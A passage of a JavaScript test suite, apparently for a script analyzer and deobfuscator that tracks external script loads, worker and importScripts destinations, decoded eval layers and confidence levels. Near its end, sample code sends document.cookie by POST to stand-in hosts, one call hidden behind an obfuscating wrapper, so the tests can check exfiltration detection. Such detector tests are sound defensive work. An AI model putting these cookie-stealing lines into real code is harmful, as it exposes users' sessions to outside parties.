  assert.deepEqual(report.input.externalScripts, ['./nested.js']);
  assert.equal(report.verdict.confidence, 'medium');
});

test('DOM insertion coverage follows sibling and chained parentElement lookups', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './next.js';
    const anchor = document.querySelector('main');
    anchor.nextElementSibling.append(script);

    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./parent.js"></script>';
    anchor.parentElement.children.item(0).previousElementSibling.after(frame);

    const child = document.createElement('script');
    const root = document.body.parentElement;
    child.src = './superseded.js';
    root.nextElementSibling.append(child);
    child.src = './root-child.js';
    root.append(child);
  `);
  assert.deepEqual(report.input.externalScripts, ['./next.js', './parent.js', './root-child.js']);
});

test('DOM relative lookups reject absent relatives and insertion beside the document root', () => {
  const frame = JSON.stringify('<iframe srcdoc="&lt;script src=&quot;./frame.js&quot;&gt;&lt;/script&gt;"></iframe>');
  const deepLookup = 'document.body' + '.nextElementSibling'.repeat(17);
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './unused.js';
    const root = document.head.parentElement;
    root.before(script);
    root.insertAdjacentElement('afterend', script);
    document.documentElement.children.item(0).parentElement.after(script);
    document.querySelector('html').after(script);
    document.querySelector('body').parentElement.before(script);
    document.querySelectorAll('html').item(0).parentElement.append(script);
    document.documentElement.parentElement.append(script);
    root.nextElementSibling.append(script);
    root.previousElementSibling.after(script);
    ${deepLookup}.append(script);
    const detached = document.createElement('div');
    detached.nextElementSibling.append(script);
    function shadow(document) { document.body.parentElement.append(script); }

    document.body.parentElement.outerHTML = ${frame};
    root.insertAdjacentHTML('afterend', ${frame});
    document.body.nextElementSibling.innerHTML = ${frame};
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.verdict.confidence, 'high');
});

test('a root-shaped selector on an unrecognized receiver preserves a possible DOM handoff', () => {
  const report = analyze(`
    const local = { querySelector() { return document.head; } };
    const script = document.createElement('script');
    script.src = './early.js';
    local.querySelector('html').append(script);
    script.src = './late.js';
    document.head.append(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./early.js', './late.js']);
});

test('DOM property lookups require bounded document-backed element and collection paths', () => {
  const deepLookup = 'document.body' + '.firstElementChild'.repeat(17);
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './unused.js';
    const detached = document.createElement('div');
    detached.children.item(0).after(script);
    detached.firstElementChild.append(script);
    detached.lastElementChild.append(script);
    document.body.children.item(runtimeIndex).append(script);
    document.body.children.namedItem(runtimeName).append(script);
    document.scripts[runtimeIndex].after(script);
    document.body.scripts.item(0).after(script);
    document.scripts.firstElementChild.after(script);
    document.children[0].after(script);
    document.firstElementChild.after(script);
    document.body.firstChild.after(script);
    ${deepLookup}.append(script);
    function shadow(document) {
      document.scripts.item(0).after(script);
      document.body.children[0].after(script);
    }
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('DOM collection accessors require supported collection and static lookup keys', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './unused.js';
    const nodes = document.querySelectorAll('div');
    nodes.namedItem('entry').append(script);
    nodes.item(runtimeIndex).append(script);
    nodes.item(-1).append(script);
    nodes.item().append(script);
    const entries = document.getElementsByTagName('div');
    entries.namedItem(runtimeName).append(script);
    entries.namedItem('').append(script);
    const detached = document.createElement('div');
    detached.getElementsByTagName('span').item(0).append(script);
    function shadow(document) {
      document.getElementsByTagName('div').namedItem('entry').append(script);
    }
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('DOM insertion coverage uses positional arguments after expanding literal spreads', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './script.js';
    document.head.insertBefore(...[], script, null);

    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./frame.js"></script>';
    document.body.insertAdjacentElement(...['before' + 'end', frame]);

    const reference = document.createElement('script');
    reference.src = './reference.js';
    document.head.replaceChild(...[document.createElement('meta'), reference]);

    const knownFirst = document.createElement('script');
    knownFirst.src = './known-first.js';
    document.head.insertBefore(...[knownFirst], ...runtimeRefs);
  `);
  assert.deepEqual(report.input.externalScripts, ['./script.js', './frame.js', './known-first.js']);
});

test('DOM literal spreads do not assume insertion from unknown positions or detached receivers', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './unused.js';
    const detached = document.createElement('div');
    detached.append(...[script]);
    function shadow(document) { document.head.append(...[script]); }
    document.head.insertBefore(...runtimeNodes, script, null);
    document.head.insertBefore(...[script, 42]);
    document.head.replaceChild(...[script, , document.createElement('meta')]);
    document.head.insertAdjacentElement(...[runtimePosition, script]);
    const list = [script];
    document.head.append(...list);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.verdict.confidence, 'high');
});

for (const insertion of [
  "document.head.replaceChildren(' ', script)",
  "document.head.replaceChild(script, document.querySelector('meta'))",
  'document.currentScript.before(script)',
  "document.currentScript.after(' ', script)",
  'document.currentScript.replaceWith(script)',
  "document.currentScript.insertAdjacentElement('BEFORE' + 'BEGIN', script)",
  "document.head.insertAdjacentElement('afterbegin', script)",
  "document.head.insertAdjacentElement('beforeend', script)",
  "document.currentScript.insertAdjacentElement('afterend', script)",
  "document.currentScript.parentElement.insertAdjacentElement('beforeend', script)",
]) {
  test(`DOM script coverage recognizes ${insertion}`, () => {
    const report = analyze(`
      const script = document.createElement('script');
      script.src = './widget.js';
      ${insertion};
    `);
    assert.deepEqual(report.input.externalScripts, ['./widget.js']);
    assert.equal(report.verdict.confidence, 'medium');
  });
}

test('DOM insertion coverage checks receivers, adjacent positions, and argument roles', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './unused.js';
    const detached = document.createElement('div');
    detached.replaceChildren(script);
    detached.after(script);
    detached.insertAdjacentElement('beforeend', script);
    function mount(document) { document.head.replaceChildren(script); }
    document.after(script);
    document.insertAdjacentElement('beforeend', script);
    document.head.insertAdjacentElement('inside', script);
    document.head.insertAdjacentElement(' beforeend', script);
    document.head.insertAdjacentElement(position, script);
    const root = document.documentElement;
    root.before(script);
    root.after(script);
    root.insertAdjacentElement('beforebegin', script);
    root.insertAdjacentElement('afterend', script);
    document.head.replaceChild(script);
    document.head.replaceChild(script, null);
    document.head.replaceChild(script, 'not a node');
    document.head.replaceChild(document.createElement('meta'), script);
    document.head.insertAdjacentElement('beforeend', document.createElement('meta'), script);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('DOM replacement preserves the src in effect at the first insertion', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './superseded.js';
    script.src = './first.js';
    document.currentScript.replaceWith(script);
    script.src = './later.js';
    document.head.append(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./first.js', './later.js']);
});

test('DOM script ordering distinguishes invalid and unknown adjacent positions', () => {
  const report = analyze(`
    const invalid = document.createElement('script');
    invalid.src = './superseded.js';
    try { document.head.insertAdjacentElement('inside', invalid); } catch {}
    invalid.src = './current.js';
    document.head.append(invalid);

    const unknown = document.createElement('script');
    unknown.src = './possible.js';
    try { document.head.insertAdjacentElement(position, unknown); } catch {}
    unknown.src = './later.js';
    document.head.append(unknown);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js', './possible.js', './later.js']);
});

test('DOM script coverage keeps the last straight-line src write before insertion', () => {
  const report = analyze(`
    const script = document.createElement('script');
    const alias = script;
    script.src = './obsolete.js';
    alias.setAttribute('src', runtimePath);
    alias.src = './current.js';
    document.head.append(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('DOM script coverage follows a single late assignment within its declaration block', () => {
  const report = analyze(`
    let script;
    script = document.createElement('script');
    const alias = script;
    script.src = './superseded.js';
    alias.src = './current.js';
    document.head.append(script);

    var data;
    data = document.createElement('script');
    data.type = 'application/json';
    data.src = runtimePath;
    document.head.append(data);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
});

test('DOM script coverage preserves late-created sources when another block can use the element', () => {
  const report = analyze(`
    let script;
    script = document.createElement('script');
    script.src = './first.js';
    (() => { document.head.append(script); })();
    script.src = './second.js';
    document.head.append(script);

    let data;
    data = document.createElement('script');
    data.type = 'application/json';
    (() => { data.type = 'module'; })();
    data.src = './enabled.js';
    document.head.append(data);
  `);
  assert.deepEqual(report.input.externalScripts, ['./first.js', './second.js', './enabled.js']);
});

test('DOM script coverage follows element and tag parameters of direct IIFEs', () => {
  const report = analyze(`
    ((element) => {
      element.src = './superseded.js';
      element.src = './element.js';
      document.head.append(element);
    })(document.createElement('script'));

    const outer = document.createElement('script');
    (function (element) {
      element.src = './outer.js';
      document.head.append(element);
    })(outer);

    (function (tag) {
      const script = document.createElement(tag);
      script.src = './tag.js';
      document.head.append(script);
    })('SCRIPT');

    ((element) => {
      element.src = runtimePath;
      document.head.append(element);
    })(document.createElement('script'));
  `);
  assert.deepEqual(report.input.externalScripts, ['./element.js', './outer.js', './tag.js']);
  assert.equal(report.input.unresolvedDOMScripts, true);
});

test('DOM script identity requires definite late writes and stable lexical IIFE parameters', () => {
  const report = analyze(`
    let conditional;
    if (enabled) conditional = document.createElement('script');
    conditional.src = './conditional.js';
    document.head.append(conditional);

    let replaced;
    replaced = document.createElement('script');
    ({ replaced } = mocks);
    replaced.src = './replaced.js';
    document.head.append(replaced);

    let late;
    late.src = './early.js';
    late = document.createElement('script');
    document.head.append(late);

    ((element) => {
      element = fakeElement;
      element.src = './changed-element.js';
      document.head.append(element);
    })(document.createElement('script'));

    ((element) => {
      function shadow(element) {
        element.src = './shadow.js';
        document.head.append(element);
      }
    })(document.createElement('script'));

    ((tag) => {
      tag = 'div';
      const element = document.createElement(tag);
      element.src = './changed-tag.js';
      document.head.append(element);
    })('script');

    (function (tag) {
      arguments[0] = 'div';
      const element = document.createElement(tag);
      element.src = './arguments.js';
      document.head.append(element);
    })('script');

    ((tag) => {
      const element = document.createElement(tag);
      element.src = './spread.js';
      document.head.append(element);
    })(...[], 'script');
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
});

test('DOM script coverage ignores a src removed before insertion', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.setAttribute('src', './unused.js');
    script.removeAttribute('s' + 'rc');
    document.head.appendChild(script);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('DOM script coverage resolves compound src writes when the previous source is known to be absent', () => {
  const report = analyze(`
    const appended = document.createElement('script');
    appended.src += './appended.js';
    document.head.append(appended);

    const fallback = document.createElement('script');
    fallback.src = './removed.js';
    fallback.removeAttribute('src');
    fallback.src ||= './fallback.js';
    document.head.append(fallback);

    const retained = document.createElement('script');
    retained.src = './retained.js';
    retained.src ||= './unused.js';
    document.head.append(retained);
  `);
  assert.deepEqual(report.input.externalScripts, ['./appended.js', './fallback.js', './retained.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
});

test('DOM compound src writes distinguish definite replacements from possible writes', () => {
  const report = analyze(`
    const appended = document.createElement('script');
    appended.src = './previous.js';
    appended.src += suffix;
    appended.src ||= './unused-after-append.js';
    document.head.append(appended);

    const maybe = document.createElement('script');
    maybe.src = runtimePath;
    maybe.src ||= './maybe.js';
    maybe.src ||= './unused-second-fallback.js';
    document.head.append(maybe);

    const conditional = document.createElement('script');
    conditional.src = './conditional.js';
    if (enabled) conditional.src += suffix;
    document.head.append(conditional);

    const late = document.createElement('script');
    late.src = './already-loaded.js';
    document.head.append(late);
    late.src += suffix;
  `);
  assert.deepEqual(report.input.externalScripts, ['./maybe.js', './conditional.js', './already-loaded.js']);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
});

test('DOM compound src coverage preserves alternatives when a removal cannot be resolved', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './possibly-retained.js';
    script.removeAttributeNS(namespace, 'src');
    script.src ||= './possible-fallback.js';
    document.head.append(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./possibly-retained.js', './possible-fallback.js']);
});

test('DOM compound src coverage respects short-circuiting for &&= and ??=', () => {
  const report = analyze(`
    const missing = document.createElement('script');
    missing.src &&= './unused.js';
    missing.src ??= './also-unused.js';
    document.head.append(missing);

    const present = document.createElement('script');
    present.src = './superseded.js';
    present.src &&= './current.js';
    document.head.append(present);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
});

test('DOM script coverage reads src set in the null or empty namespace', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './superseded.js';
    script.setAttributeNS(null, 's' + 'rc', './current.js');
    document.head.append(script);

    const another = document.createElement('script');
    another.setAttributeNS('', 'src', './another.js');
    another.setAttributeNS('urn:example', 'src', './namespaced.js');
    another.setAttributeNS(null, 'SRC', './uppercase.js');
    another.toggleAttribute('src', true);
    document.head.append(another);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js', './another.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('DOM script coverage omits src removed by a namespace call or forced toggle before insertion', () => {
  const report = analyze(`
    const first = document.createElement('script');
    first.src = './unused.js';
    first.removeAttributeNS('', 'src');
    document.head.append(first);

    const second = document.createElement('script');
    second.src = runtimePath;
    const force = !true;
    second.toggleAttribute('SRC', force);
    document.head.append(second);

    const third = document.createElement('script');
    third.src = './retained.js';
    third.removeAttributeNS('urn:example', 'src');
    third.removeAttributeNS(null, 'SRC');
    document.head.append(third);
  `);
  assert.deepEqual(report.input.externalScripts, ['./retained.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
});

test('DOM script coverage preserves src removed after insertion by a namespace call or forced toggle', () => {
  const report = analyze(`
    const first = document.createElement('script');
    first.setAttributeNS('', 'src', './loaded.js');
    document.head.append(first);
    first.removeAttributeNS(null, 'src');

    const second = document.createElement('script');
    second.src = './also-loaded.js';
    document.head.append(second);
    second.toggleAttribute('src', false);
  `);
  assert.deepEqual(report.input.externalScripts, ['./loaded.js', './also-loaded.js']);
});

test('DOM script coverage retains src when a forced toggle may remove a different namespace', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.setAttributeNS('urn:example', 'src', './namespaced.js');
    script.src = './retained.js';
    script.toggleAttribute('src', false);
    document.head.append(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./retained.js']);
});

test('DOM script coverage retains possible loads around conditional and repeated insertion', () => {
  const report = analyze(`
    const conditional = document.createElement('script');
    conditional.src = './maybe.js';
    if (ready) document.head.append(conditional);
    conditional.removeAttribute('src');
    document.head.append(conditional);

    const repeated = document.createElement('script');
    for (let i = 0; i < count; i++) {
      repeated.src = './possibly-connected.js';
      repeated.removeAttribute('src');
      document.head.append(repeated);
    }

    const late = document.createElement('script');
    late.src = './unused.js';
    late.removeAttribute('src');
    document.body.append(late);
    late.src = './late.js';
    late.removeAttribute('src');
  `);
  assert.deepEqual(report.input.externalScripts, ['./maybe.js', './possibly-connected.js', './late.js']);
});

test('DOM script coverage retains a destination when the element may have been inserted by another call', () => {
  const report = analyze(`
    function attach(node) { document.head.appendChild(node); }
    const script = document.createElement('script');
    script.src = './first.js';
    attach(script);
    script.src = './second.js';
    document.head.append(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./first.js', './second.js']);
});

test('DOM script coverage follows document lookups and observes a cleared type', () => {
  const report = analyze(`
    const one = document.createElement('SCRIPT');
    one.type = 'application/json';
    one.removeAttribute('type');
    one.src = new URL('./widget.js', import.meta.url);
    document.querySelector('head').appendChild(one);
    const two = document.createElement('script');
    two.src = './helpers.js';
    const first = document.getElementsByTagName('script')[0];
    first.parentNode.insertBefore(two, first);
  `);
  assert.deepEqual(report.input.externalScripts, ['./widget.js', './helpers.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('DOM script coverage uses the last ordered type before insertion', () => {
  const report = analyze(`
    const data = document.createElement('script');
    data.type = 'module';
    data.src = unknownDataPath;
    data.setAttribute('TYPE', 'application/json');
    document.head.append(data);

    const active = document.createElement('script');
    active.setAttribute('type', 'application/json');
    active.src = './active.js';
    const alias = active;
    alias.type = 'module';
    document.head.append(alias);

    const primitive = document.createElement('script');
    primitive.type = 'module';
    primitive.setAttribute('type', null);
    primitive.src = './inert.js';
    document.head.append(primitive);
  `);
  assert.deepEqual(report.input.externalScripts, ['./active.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('uncertain DOM type changes preserve possible script destinations', () => {
  const report = analyze(`
    const compound = document.createElement('script');
    compound.type = 'application/';
    compound.type += 'javascript';
    compound.src = './compound.js';
    document.head.append(compound);

    const removed = document.createElement('script');
    removed.type = 'application/json';
    removed.removeAttribute(attributeName);
    removed.src = './removed.js';
    document.head.append(removed);

    const condition = document.createElement('script');
    condition.type = 'application/json';
    if (enabled) condition.type = 'module';
    condition.src = './conditional.js';
    document.head.append(condition);

    const passed = document.createElement('script');
    passed.type = 'application/json';
    passed.src = './handoff.js';
    function attach(node) {
      node.type = 'module';
      document.head.append(node);
    }
    attach(passed);
    document.head.append(passed);

    const namespaced = document.createElement('script');
    namespaced.type = 'module';
    namespaced.type = 'application/json';
    namespaced.setAttributeNS(null, 'type', 'module');
    namespaced.src = './namespace-set.js';
    document.head.append(namespaced);

    const removedNS = document.createElement('script');
    removedNS.type = 'application/json';
    removedNS.removeAttributeNS([], 'type');
    removedNS.src = './namespace-removed.js';
    document.head.append(removedNS);
  `);
  assert.deepEqual(report.input.externalScripts, [
    './compound.js', './removed.js', './conditional.js', './handoff.js', './namespace-set.js', './namespace-removed.js',
  ]);
});

test('DOM type changes do not hide possible loads at later insertions or src writes', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.type = 'application/json';
    script.src = './reinserted.js';
    document.head.append(script);
    script.type = 'module';
    document.body.append(script);

    const late = document.createElement('script');
    late.type = 'application/json';
    document.head.append(late);
    late.type = 'module';
    late.src = './late.js';
  `);
  assert.deepEqual(report.input.externalScripts, ['./reinserted.js', './late.js']);
});

test('browser script load coverage includes decoded layers', () => {
  const layer = `
    navigator.serviceWorker.register('./worker.js');
    const script = document.createElement('script');
    script.src = runtimePath;
    document.currentScript.parentNode.insertBefore(script, document.currentScript);
  `;
  const report = analyze(`eval(${JSON.stringify(layer)});`);
  assert.deepEqual(report.input.externalScripts, ['./worker.js']);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
});

test('unresolved worker destinations limit coverage without inventing script references', () => {
  const source = `new Worker(workerPath); const Start = self.SharedWorker; new Start('./' + entry);`;
  const report = analyze(source);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.risk, 'none');
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.verdict.reasons.filter((reason) => /worker destination could not be resolved/i.test(reason)).length, 1);

  const broken = analyze(`<script>${source}</script><script>let = (</script>`);
  assert.equal(broken.input.unresolvedWorkerScripts, true);
  assert.equal(broken.verdict.confidence, 'low');
});

test('worker coverage uses the last successful analysis of each decoded layer', () => {
  const layer = `const table = { abcde: function(a, b) { return a + b; } };
    new Worker(table.abcde('./', 'setup.js'));`;
  const source = `eval(${JSON.stringify(layer)});`;
  const resolved = analyze(source);
  assert.deepEqual(resolved.input.externalScripts, ['./setup.js']);
  assert.equal(resolved.input.unresolvedWorkerScripts, undefined);

  const mixed = analyze(`${source} eval('new SharedWorker(workerPath)');`);
  assert.deepEqual(mixed.input.externalScripts, ['./setup.js']);
  assert.equal(mixed.input.unresolvedWorkerScripts, true);
});

test('worker detection preserves the blob finding when the URL is unresolved', () => {
  const report = analyze(`new Worker(URL.createObjectURL(new Blob(['console.info(1)'])));`);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.ok(report.findings.some(({ id }) => id === 'blob-code-execution'));
});

test('importScripts lists known arguments and shares the external script collector', () => {
  const report = analyze(`
    new Worker('./setup.js');
    importScripts('./setup.js', './literal.js', unknownPath, './' + 'after.js');
    const host = globalThis;
    const load = host['import' + 'Scripts'];
    load('https://cdn.example.test/helpers.js');
    self.importScripts('./literal.js', './qualified.js');
  `);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.deepEqual(report.input.externalScripts, [
    './setup.js', './literal.js', './after.js', 'https://cdn.example.test/helpers.js', './qualified.js',
  ]);
  assert.equal(report.input.unresolvedImportScripts, true);
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
});

test('importScripts keeps all known destinations around unknown spreads and array holes', () => {
  const report = analyze(`
    const { importScripts: load } = self;
    const target = new URL('./module.js', import.meta.url);
    load('./first.js', ...['./nested.js', ...[target]], ...runtimeArgs, ...[, './after-hole.js']);
    function local(importScripts) { importScripts(...['./local.js']); }
  `);
  assert.deepEqual(report.input.externalScripts, ['./first.js', './nested.js', './module.js', './after-hole.js']);
  assert.equal(report.input.unresolvedImportScripts, true);
});

test('loader spreads that exceed the expansion budget remain unresolved', () => {
  const items = Array(256).fill("'./beyond-budget.js'").join(',');
  const report = analyze(`importScripts(...[${items}], './after.js');`);
  assert.deepEqual(report.input.externalScripts, ['./after.js']);
  assert.equal(report.input.unresolvedImportScripts, true);
});

test('native worker and importScripts blob findings include destinations passed by spread', () => {
  const report = analyze(`
    new Worker(...['blob:https://example.test/worker']);
    importScripts(...['blob:https://example.test/helper']);
    new Worker(...[, 'blob:https://example.test/not-the-first']);
    function local(Worker, importScripts) {
      new Worker(...['blob:https://example.test/local-worker']);
      importScripts(...['blob:https://example.test/local-helper']);
    }
  `);
  const finding = report.findings.find(({ id }) => id === 'blob-code-execution');
  assert.equal(finding?.evidence.occurrences.length, 2);
});

test('importScripts checks the lexical callee for coverage and blob findings', () => {
  const local = analyze(`
    function start(importScripts) { importScripts(unknownPath, 'blob:https://example.test/id'); }
    function run(self) { self.importScripts(unknownPath); }
    importScripts();
  `);
  assert.deepEqual(local.input.externalScripts, []);
  assert.equal(local.input.unresolvedImportScripts, undefined);
  assert.equal(local.verdict.confidence, 'high');
  assert.ok(!local.findings.some(({ id }) => id === 'blob-code-execution'));

  const blob = analyze(`self.importScripts(URL.createObjectURL(new Blob(['console.info(1)'])));`);
  assert.deepEqual(blob.input.externalScripts, []);
  assert.equal(blob.input.unresolvedImportScripts, true);
  assert.ok(blob.findings.some(({ id }) => id === 'blob-code-execution'));
});

test('unresolved importScripts destinations cap confidence without adding script references', () => {
  const source = `importScripts(path); self.importScripts('./' + feature);`;
  const report = analyze(source);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedImportScripts, true);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.verdict.reasons.filter((reason) => /importScripts\(\) destination could not be resolved/i.test(reason)).length, 1);

  const broken = analyze(`<script>${source}</script><script>let = (</script>`);
  assert.equal(broken.input.unresolvedImportScripts, true);
  assert.equal(broken.verdict.confidence, 'low');
});

test('importScripts coverage uses the last successful analysis of each decoded layer', () => {
  const layer = `const table = { abcde: function(a, b) { return a + b; } };
    importScripts(table.abcde('./', 'setup.js'));`;
  const source = `eval(${JSON.stringify(layer)});`;
  const resolved = analyze(source);
  assert.deepEqual(resolved.input.externalScripts, ['./setup.js']);
  assert.equal(resolved.input.unresolvedImportScripts, undefined);

  const mixed = analyze(`${source} eval('self.importScripts(unknownPath)');`);
  assert.deepEqual(mixed.input.externalScripts, ['./setup.js']);
  assert.equal(mixed.input.unresolvedImportScripts, true);
});

test('unresolved import destinations limit coverage without inventing script references', () => {
  const source = `import(modulePath); import('./' + featureName);`;
  const report = analyze(source);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDynamicImports, true);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.risk, 'none');
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.verdict.reasons.filter((reason) => /import\(\) destination could not be resolved/i.test(reason)).length, 1);

  const broken = analyze(`<script>${source}</script><script>let = (</script>`);
  assert.equal(broken.input.unresolvedDynamicImports, true);
  assert.equal(broken.verdict.confidence, 'low');
});

test('unresolved imports inside a decoded layer contribute to coverage', () => {
  const report = analyze(`eval('import(modulePath)');`);
  assert.equal(report.input.unresolvedDynamicImports, true);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.verdict.confidence, 'medium');
});

test('local exports and quoted import examples leave external coverage alone', () => {
  const report = analyze(`export const text = 'import(modulePath)';`);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDynamicImports, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('non-executable script data does not limit confidence as an external script', () => {
  const report = analyze('<script type="application/json" src="/settings.json"></script><script>const ready = true;</script>');
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.verdict.confidence, 'high');
});

test('external SVG scripts contribute to partial coverage', () => {
  const source = '<svg><script href="/draw.js" xlink:href="/fallback.js"></script>' +
    '<script xlink:href="/legacy.js"></script><foreignObject><script src="/html.js"></script></foreignObject></svg>';
  const report = analyze(source);
  assert.deepEqual(report.input.externalScripts, ['/draw.js', '/legacy.js', '/html.js']);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
});

test('external scripts in markup pieced together by PHP are listed as unanalyzed', () => {
  const report = analyze(`<?php echo '<scr' . 'ipt src="/assets/app.js"></scr' . 'ipt>'; ?>`);
  assert.deepEqual(report.input.externalScripts, ['/assets/app.js']);
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
});

test('constant character and byte conversions recover the same layer', () => {
  for (const expr of [
    'String.fromCodePoint(97,40,41)',
    'String.fromCharCode.apply(null,[97,40,41])',
    'String.fromCharCode(97,...[40,41])',
    '[97,40,41].map(n=>String.fromCharCode(n)).join("")',
    'Buffer.from("612829","hex").toString("utf8")',
    'Buffer.from("YSgp","base64").toString()',
    'new TextDecoder().decode(new Uint8Array([97,40,41]))',
    '"a##".replace(/##/,"()")',
    '"#a#()".replace(/#/g,"")',
  ]) {
    const report = analyze(`eval(${expr})`);
    assert.deepEqual(report.deobfuscated.layers.map(l => l.code), ['a()'], expr);
    assert.equal(report.verdict.confidence, 'high', expr);
  }
  assert.match(analyze('const face=String.fromCodePoint(128512)').deobfuscated.code, /😀/);
  assert.match(analyze('const s=Buffer.from("efbbbf61","hex").toString()').deobfuscated.code, /\ufeffa/);
});

test('unsupported conversions, mutated arrays and local bindings stay unresolved', () => {
  for (const source of [
    'function f(Buffer){eval(Buffer.from("612829","hex").toString())}',
    'import TextDecoder from "custom"; eval(new TextDecoder().decode(new Uint8Array([97])))',
    'const a=[97]; a.push(98); eval(String.fromCodePoint(...a))',
    'eval(String.fromCodePoint(1114112))',
    'eval("a##".replace(/#+/,"()"))',
    'eval([97].map(x=>String.fromCharCode(x+1)).join(""))',
    'eval(Buffer.from("6","hex").toString())',
    'eval("a".repeat(2000).replace(/a/g, "a".repeat(2000)))',
  ]) {
    const report = analyze(source);
    assert.equal(report.deobfuscated.layers.length, 0, source);
    assert.equal(report.verdict.confidence, 'medium', source);
  }
});

test('unresolved code in a nested layer is reported once, known non-string eval is ignored', () => {
  const report = analyze('eval("eval(input);new Function(input)")');
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.metadata.diagnostics.filter(s => s.includes('resolved statically')).length, 1);
  assert.equal(analyze('eval(42);eval();setTimeout(()=>{},1)').verdict.confidence, 'high');
});

test('invalid layers lower confidence without marking the outer script malformed', () => {
  const report = analyze('eval("const x=;")');
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.metadata.diagnostics.join(), /layer could not be parsed/);
});

test('decoded layers contribute indicators from their original and rewritten code', async () => {
  const payload = 'const host = "https://" + "metrics.example.test" + "/ping"; ' +
    'const unused = false ? "https://original.example.test/read" : "skip";';
  const report = analyze(`eval(atob("${Buffer.from(payload).toString('base64')}"))`);
  const [layer] = report.deobfuscated.layers;
  assert.equal(layer.originalCode, payload);
  assert.match(layer.code, /"https:\/\/metrics\.example\.test\/ping"/);
  assert.doesNotMatch(layer.code, /original\.example\.test/);
  assert.ok(report.indicators.urls.includes('https://metrics.example.test/ping'));
  assert.ok(report.indicators.urls.includes('https://original.example.test/read'));
  const formatted = await formatReadable(report.deobfuscated, report.input.kind);
  assert.equal(formatted.layers[0].originalCode, payload);
  assert.deepEqual(formatted.layers[0].origins, layer.origins);
});

test('unflattening adds newly revealed exfiltration evidence without repeating a visible call', () => {
  const visible = `fetch('https://one.example.test/report', { method: 'POST', body: document.cookie })`;
  const source = `${visible};
    const table = { abcde: function(f, u, p) { return f(u, p); }, fghij: 'POST' };
    table.abcde(fetch, 'https://two.example.test/report', { method: table.fghij, body: document.cookie + suffix });`;
  const report = analyze(source);
  const findings = report.findings.filter(({ id }) => id === 'data-exfiltration');
  assert.equal(findings.length, 1);
  const occurrences = findings[0].evidence.occurrences;
  assert.deepEqual(occurrences.map(({ detail }) => detail), [
